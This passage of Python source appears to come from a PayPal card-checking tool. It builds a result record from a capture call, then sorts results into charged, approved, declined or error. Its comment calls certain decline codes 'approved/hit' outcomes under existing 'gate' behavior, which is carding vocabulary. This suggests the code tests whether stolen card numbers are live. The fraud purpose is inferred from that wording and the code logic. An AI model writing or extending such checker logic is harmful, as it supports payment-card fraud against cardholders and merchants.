            'status': str(result.get('status') or 'UNKNOWN').upper(),
            'code': str(result.get('code') or ''),
            'reason': reason,
            'message': reason,
            'response': reason,
            'http': approve_response.status_code,
            'elapsed': elapsed,
            'capture_id': result.get('capture_id'),
            'order_id': result.get('order_id'),
            'amount': result.get('amount'),
            'processor_response': result.get('processor_response') or {},
            'debug_id': result.get('debug_id'),
        }


def classify(result: dict | None) -> str:
    """Map PayPal capture result to charged | approved | declined | error."""
    if not isinstance(result, dict):
        return 'error'
    status = str(result.get('status') or '').upper()
    code = str(result.get('code') or '').strip()
    if status == 'COMPLETED':
        return 'charged'
    # Preserve existing gate behavior: these processor responses count as
    # approved/hit outcomes even when the capture status is DECLINED.
    if code in ('0000', '5120', '5650') or status == 'APPROVED':
        return 'approved'
    if status in DECLINED_CAPTURE_STATUSES:
        return 'declined'
    return 'error'


def should_retry(result: dict | None) -> bool:
    return classify(result) == 'error'
